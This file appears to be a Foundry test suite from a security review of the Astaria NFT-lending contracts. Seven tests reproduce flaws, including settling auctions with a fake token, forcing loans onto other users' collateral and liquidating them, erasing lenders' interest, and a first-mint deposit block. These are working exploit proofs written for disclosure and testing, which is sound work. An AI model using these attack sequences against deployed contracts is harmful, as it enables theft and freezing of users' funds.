// SPDX-License-Identifier: BUSL-1.1
pragma solidity =0.8.17;

import "core/test/TestHelpers.t.sol";
import {MockERC20} from "solmate/test/utils/mocks/MockERC20.sol";
import {IUniqueValidator} from "core/strategies/UniqueValidator.sol";
import {
  ClonesWithImmutableArgs
} from "clones-with-immutable-args/ClonesWithImmutableArgs.sol";

// Minimal stand-in for the PublicVault side of WithdrawProxy (A-06 unit proof only):
// makes exactly the calls PublicVault makes (setWithdrawRatio in processEpoch,
// handleNewLiquidation in updateVaultAfterLiquidation) and answers getCurrentEpoch /
// increaseYIntercept / decreaseYIntercept like a PublicVault one epoch later.
contract MockVaultForWP {
  uint64 public epoch = 1;

  function getCurrentEpoch() external view returns (uint64) {
    return epoch;
  }

  function increaseYIntercept(uint256) external {}

  function decreaseYIntercept(uint256) external {}

  function setRatio(WithdrawProxy wp, uint256 r) external {
    wp.setWithdrawRatio(r);
  }

  function addLiq(WithdrawProxy wp, uint256 expected) external {
    wp.handleNewLiquidation(expected, 0);
  }
}

contract ReviewATest is TestHelpers {
  using CollateralLookup for address;

  address attacker = address(0xA77AC4);
  address liquidatorA = address(0x11D);

  // ---------- helpers (no ffi: single-leaf merkle root + vm.sign) ----------
  function _terms(
    address vault,
    uint256 pk,
    address tokenContract,
    uint256 tokenId,
    ILienToken.Details memory d,
    uint256 amount,
    ILienToken.Stack[] memory stack
  ) internal returns (IAstariaRouter.Commitment memory c) {
    c.tokenContract = tokenContract;
    c.tokenId = tokenId;
    c.lienRequest.nlrDetails = abi.encode(
      IUniqueValidator.Details({
        version: uint8(1),
        token: tokenContract,
        tokenId: tokenId,
        borrower: address(0),
        lien: d
      })
    );
    c.lienRequest.merkle.root = keccak256(c.lienRequest.nlrDetails);
    c.lienRequest.merkle.proof = new bytes32[](0);
    c.lienRequest.strategy.version = 0;
    c.lienRequest.strategy.deadline = block.timestamp + 10 days;
    c.lienRequest.strategy.vault = vault;
    c.lienRequest.stack = stack;
    c.lienRequest.amount = amount;
    _sign(c, vault, pk);
  }

  function _sign(
    IAstariaRouter.Commitment memory c,
    address vault,
    uint256 pk
  ) internal {
    bytes32 digest = keccak256(
      _generateEncodedStrategyData(
        vault,
        c.lienRequest.strategy.deadline,
        c.lienRequest.merkle.root
      )
    );
    (c.lienRequest.v, c.lienRequest.r, c.lienRequest.s) = vm.sign(pk, digest);
  }

  function _borrow(
    address who,
    address vault,
    uint256 pk,
    address nft,
    uint256 id,
    ILienToken.Details memory d,
    uint256 amount
  ) internal returns (ILienToken.Stack[] memory stack) {
    IAstariaRouter.Commitment[] memory cs = new IAstariaRouter.Commitment[](
      1
    );
    cs[0] = _terms(vault, pk, nft, id, d, amount, new ILienToken.Stack[](0));
    vm.startPrank(who);
    ERC721(nft).setApprovalForAll(address(ASTARIA_ROUTER), true);
    COLLATERAL_TOKEN.setApprovalForAll(address(ASTARIA_ROUTER), true);
    (, stack) = ASTARIA_ROUTER.commitToLiens(cs);
    vm.stopPrank();
  }

  function _newNft(address to, uint256 id) internal returns (address) {
    TestNFT nft = new TestNFT(0);
    nft.mint(to, id);
    return address(nft);
  }

  // =========================================================================
  // A-01: anyone settles a live liquidation auction through
  // ClearingHouse.safeTransferFrom with a worthless token of their choice.
  // =========================================================================
  function testA01_settleAuctionWithFakeToken() public {
    address nft = _newNft(borrower, 1);
    address pv = _createPublicVault(strategistOne, strategistTwo, 14 days);
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pv);

    ILienToken.Stack[] memory stack = _borrow(
      borrower,
      pv,
      strategistOnePK,
      nft,
      1,
      standardLienDetails,
      10 ether
    );
    uint256 collateralId = nft.computeId(1);

    vm.warp(block.timestamp + 10 days + 1);
    vm.prank(liquidatorA);
    ASTARIA_ROUTER.liquidate(stack, 0);

    uint256 vaultWethBefore = WETH9.balanceOf(pv);
    uint256 yBefore = PublicVault(pv).getYIntercept();
    ClearingHouse ch = COLLATERAL_TOKEN.getClearingHouse(collateralId);

    // attacker: worthless token, sent straight to the ClearingHouse
    vm.startPrank(attacker);
    MockERC20 fake = new MockERC20("FAKE", "FAKE", 18);
    fake.mint(address(ch), 1000 ether);
    ch.safeTransferFrom(
      attacker,
      attacker,
      uint256(uint160(address(fake))),
      0,
      ""
    );
    vm.stopPrank();

    // lien wiped, vault paid in junk, no WETH arrived, yIntercept not cut
    assertEq(LIEN_TOKEN.getCollateralState(collateralId), bytes32(0));
    assertEq(WETH9.balanceOf(pv), vaultWethBefore, "vault got no WETH");
    assertGt(fake.balanceOf(pv), 10 ether, "vault paid in fake token");
    assertEq(PublicVault(pv).getYIntercept(), yBefore, "loss not booked");
    // collateral token burned, NFT stranded in the ClearingHouse
    vm.expectRevert();
    COLLATERAL_TOKEN.ownerOf(collateralId);
    assertEq(ERC721(nft).ownerOf(1), address(ch));
    (address tc, ) = COLLATERAL_TOKEN.getUnderlying(collateralId);
    assertEq(tc, address(0), "underlying record deleted");
  }

  // A-01 (variant): no liquidation at all. On a healthy loan the auction data
  // is empty (price 0), so a zero-balance call wipes the lien stack hash and
  // burns the CollateralToken: the loan can never be repaid or liquidated.
  function testA01b_wipeHealthyLoanNoPayment() public {
    address nft = _newNft(borrower, 2);
    address pv = _createPublicVault(strategistOne, strategistTwo, 14 days);
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pv);
    ILienToken.Stack[] memory stack = _borrow(
      borrower,
      pv,
      strategistOnePK,
      nft,
      2,
      standardLienDetails,
      10 ether
    );
    uint256 collateralId = nft.computeId(2);
    ClearingHouse ch = COLLATERAL_TOKEN.getClearingHouse(collateralId);

    vm.startPrank(attacker);
    MockERC20 fake = new MockERC20("FAKE", "FAKE", 18);
    ch.safeTransferFrom(
      attacker,
      attacker,
      uint256(uint160(address(fake))),
      0,
      ""
    );
    vm.stopPrank();

    assertEq(LIEN_TOKEN.getCollateralState(collateralId), bytes32(0));
    vm.expectRevert();
    COLLATERAL_TOKEN.ownerOf(collateralId);
    assertEq(ERC721(nft).ownerOf(2), address(ch), "NFT stranded");

    // the borrower cannot repay any more (EMPTY_STATE), the lien is orphaned
    vm.warp(block.timestamp + 1 days);
    vm.deal(borrower, 20 ether);
    vm.startPrank(borrower);
    WETH9.deposit{value: 20 ether}();
    WETH9.approve(address(TRANSFER_PROXY), 20 ether);
    vm.expectRevert();
    LIEN_TOKEN.makePayment(collateralId, stack, 0, 20 ether);
    vm.stopPrank();
    // and after expiry nobody can liquidate it
    vm.warp(stack[0].point.end + 1);
    vm.expectRevert();
    ASTARIA_ROUTER.liquidate(stack, 0);
    assertEq(LIEN_TOKEN.ownerOf(stack[0].point.lienId), pv, "lien still open");
  }

  // =========================================================================
  // A-02: PublicVault.buyoutLien never books the bought lien in the buying
  // PublicVault (slope / liensOpenForEpoch): the borrower can no longer repay
  // and the lien can no longer be liquidated.
  // =========================================================================
  function testA02_buyoutIntoPublicVaultBricksLien() public {
    address nft = _newNft(borrower, 7);
    address pv1 = _createPublicVault(strategistOne, strategistTwo, 14 days);
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pv1);
    address pv2 = _createPublicVault(strategistTwo, strategistOne, 14 days);
    _lendToVault(Lender({addr: address(2), amountToLend: 50 ether}), pv2);

    ILienToken.Stack[] memory stack = _borrow(
      borrower,
      pv1,
      strategistOnePK,
      nft,
      7,
      standardLienDetails,
      10 ether
    );

    vm.warp(block.timestamp + 3 days);
    IAstariaRouter.Commitment memory refi = _terms(
      pv2,
      strategistTwoPK,
      nft,
      7,
      refinanceLienDetails,
      10 ether,
      stack
    );
    vm.prank(borrower);
    (ILienToken.Stack[] memory newStack, ) = VaultImplementation(pv2)
      .buyoutLien(stack, 0, refi);

    assertEq(LIEN_TOKEN.ownerOf(newStack[0].point.lienId), pv2);
    assertEq(PublicVault(pv2).getSlope(), 0, "buyer slope never increased");

    // full repayment before expiry reverts
    vm.warp(block.timestamp + 1 days);
    uint256 owed = LIEN_TOKEN.getOwed(newStack[0]);
    vm.deal(borrower, owed * 2);
    vm.startPrank(borrower);
    WETH9.deposit{value: owed * 2}();
    WETH9.approve(address(TRANSFER_PROXY), owed * 2);
    vm.expectRevert();
    LIEN_TOKEN.makePayment(newStack[0].lien.collateralId, newStack, 0, owed);
    vm.stopPrank();

    // liquidation after expiry reverts too
    vm.warp(newStack[0].point.end + 1);
    vm.prank(liquidatorA);
    vm.expectRevert();
    ASTARIA_ROUTER.liquidate(newStack, 0);
  }

  // =========================================================================
  // A-03: PublicVault.handleBuyoutLien resets `last` without accruing:
  // accrued interest of every other lien of the selling vault is erased.
  // =========================================================================
  uint256 internal a03Before;
  uint256 internal a03InterestB;
  uint256 internal a03FeeA;

  function testA03_handleBuyoutLienErasesOtherLiensInterest() public {
    address nftA = _newNft(borrower, 1);
    address pv = _createPublicVault(strategistOne, strategistTwo, 14 days);
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pv);

    ILienToken.Stack[] memory stackA = _borrow(
      borrower,
      pv,
      strategistOnePK,
      nftA,
      1,
      standardLienDetails,
      10 ether
    );
    {
      address nftB = _newNft(borrower, 2);
      ILienToken.Stack[] memory stackB = _borrow(
        borrower,
        pv,
        strategistOnePK,
        nftB,
        2,
        standardLienDetails,
        10 ether
      );
      vm.warp(block.timestamp + 3 days);
      a03Before = PublicVault(pv).totalAssets();
      a03InterestB = uint256(LIEN_TOKEN.getOwed(stackB[0])) - 10 ether;
      (uint256 owedA, uint256 buyoutA) = LIEN_TOKEN.getBuyout(stackA[0]);
      a03FeeA = buyoutA - owedA;
    }

    address priv = _createPrivateVault(strategistOne, strategistTwo);
    _lendToPrivateVault(
      Lender({addr: strategistOne, amountToLend: 50 ether}),
      priv
    );
    IAstariaRouter.Commitment memory refi = _terms(
      priv,
      strategistOnePK,
      nftA,
      1,
      refinanceLienDetails,
      10 ether,
      stackA
    );
    vm.prank(borrower);
    VaultImplementation(priv).buyoutLien(stackA, 0, refi);

    uint256 afterTA = PublicVault(pv).totalAssets();
    // correct value: before + buyout fee. Observed: interest of lien B is gone.
    assertGt(a03InterestB, 0.01 ether);
    assertApproxEqAbs(afterTA, a03Before + a03FeeA - a03InterestB, 1e6);
    assertLt(afterTA, a03Before, "LP value dropped on a profitable buyout");
  }

  // =========================================================================
  // A-04: anyone can open a loan against another user's CollateralToken by
  // calling VaultImplementation.commitToLien directly with receiver = holder,
  // pick a 1-minute strategy, then liquidate the NFT.
  // =========================================================================
  function testA04_forcedLoanOnHolderThenLiquidate() public {
    address nft = _newNft(borrower, 3);
    // victim only deposited the NFT (holds the CollateralToken), no loan
    vm.prank(borrower);
    ERC721(nft).safeTransferFrom(borrower, address(COLLATERAL_TOKEN), 3, "");
    uint256 collateralId = nft.computeId(3);
    assertEq(COLLATERAL_TOKEN.ownerOf(collateralId), borrower);

    address pv = _createPublicVault(strategistOne, strategistTwo, 14 days);
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pv);

    // public strategy of the vault: 1-minute loan, any borrower
    IAstariaRouter.Commitment memory c = _terms(
      pv,
      strategistOnePK,
      nft,
      3,
      shortNSweet,
      1 ether,
      new ILienToken.Stack[](0)
    );
    vm.prank(attacker);
    (, ILienToken.Stack[] memory stack, ) = VaultImplementation(pv)
      .commitToLien(c, borrower);
    assertTrue(LIEN_TOKEN.getCollateralState(collateralId) != bytes32(0));
    assertEq(WETH9.balanceOf(borrower), 1 ether);

    vm.warp(block.timestamp + 1 minutes);
    vm.prank(attacker);
    ASTARIA_ROUTER.liquidate(stack, 0);
    assertEq(
      LIEN_TOKEN.getCollateralState(collateralId),
      bytes32("ACTIVE_AUCTION")
    );
    assertEq(LIEN_TOKEN.getAuctionLiquidator(collateralId), attacker);
  }

  // =========================================================================
  // A-05: private Vault.withdraw always reverts (transferFrom from itself
  // without allowance): the strategist's idle deposit is stuck.
  // =========================================================================
  function testA05_privateVaultWithdrawReverts() public {
    address priv = _createPrivateVault(strategistOne, strategistTwo);
    _lendToPrivateVault(
      Lender({addr: strategistOne, amountToLend: 50 ether}),
      priv
    );
    assertEq(WETH9.balanceOf(priv), 50 ether);
    vm.prank(strategistOne);
    vm.expectRevert();
    Vault(priv).withdraw(1 ether);
    assertEq(WETH9.balanceOf(priv), 50 ether);
  }

  // =========================================================================
  // A-06: WithdrawProxy.claim scales withdrawRatio (1e18) by 10**decimals:
  // for a 6-decimal asset claim reverts (and so does processEpoch).
  // =========================================================================
  function _wp(address asset, address vault) internal returns (WithdrawProxy) {
    WithdrawProxy impl = new WithdrawProxy();
    return
      WithdrawProxy(
        ClonesWithImmutableArgs.clone(
          address(impl),
          abi.encodePacked(
            address(ASTARIA_ROUTER),
            uint8(IAstariaRouter.ImplementationType.WithdrawProxy),
            asset,
            vault,
            uint64(1)
          )
        )
      );
  }

  function testA06_withdrawProxyClaimNon18Decimals() public {
    // 18 decimals: works, splits 50/50
    MockERC20 t18 = new MockERC20("T18", "T18", 18);
    MockVaultForWP v18 = new MockVaultForWP();
    WithdrawProxy wp18 = _wp(address(t18), address(v18));
    v18.setRatio(wp18, 0.5e18);
    v18.addLiq(wp18, 100e18);
    t18.mint(address(wp18), 100e18);
    vm.warp(block.timestamp + 1);
    wp18.claim();
    assertEq(t18.balanceOf(address(v18)), 50e18);

    // 6 decimals: same economic state, claim reverts
    MockERC20 t6 = new MockERC20("T6", "T6", 6);
    MockVaultForWP v6 = new MockVaultForWP();
    WithdrawProxy wp6 = _wp(address(t6), address(v6));
    v6.setRatio(wp6, 0.5e18);
    v6.addLiq(wp6, 100e6);
    t6.mint(address(wp6), 100e6);
    vm.warp(block.timestamp + 1);
    vm.expectRevert();
    wp6.claim();
    // LPs cannot redeem either while finalAuctionEnd != 0
    assertGt(wp6.getFinalAuctionEnd(), 0);
  }

  // =========================================================================
  // A-07: first mint on an empty PublicVault costs a flat 10e18 assets for any
  // share amount (previewMint), which then blocks every normal deposit.
  // =========================================================================
  function testA07_firstMintDosDeposits() public {
    address pv = _createPublicVault(strategistOne, strategistTwo, 14 days);
    vm.deal(attacker, 10 ether);
    vm.startPrank(attacker);
    WETH9.deposit{value: 10 ether}();
    WETH9.approve(pv, 10 ether);
    PublicVault(pv).mint(1, attacker); // 1 wei of shares for 10 WETH
    vm.stopPrank();
    assertEq(PublicVault(pv).totalSupply(), 1);
    assertEq(PublicVault(pv).totalAssets(), 10 ether);

    // an honest 500 WETH deposit now mints 50 shares -> reverts VALUE_TOO_SMALL
    vm.deal(address(1), 500 ether);
    vm.startPrank(address(1));
    WETH9.deposit{value: 500 ether}();
    WETH9.approve(pv, 500 ether);
    vm.expectRevert(bytes("VALUE_TOO_SMALL"));
    PublicVault(pv).deposit(500 ether, address(1));
    vm.stopPrank();
  }
}
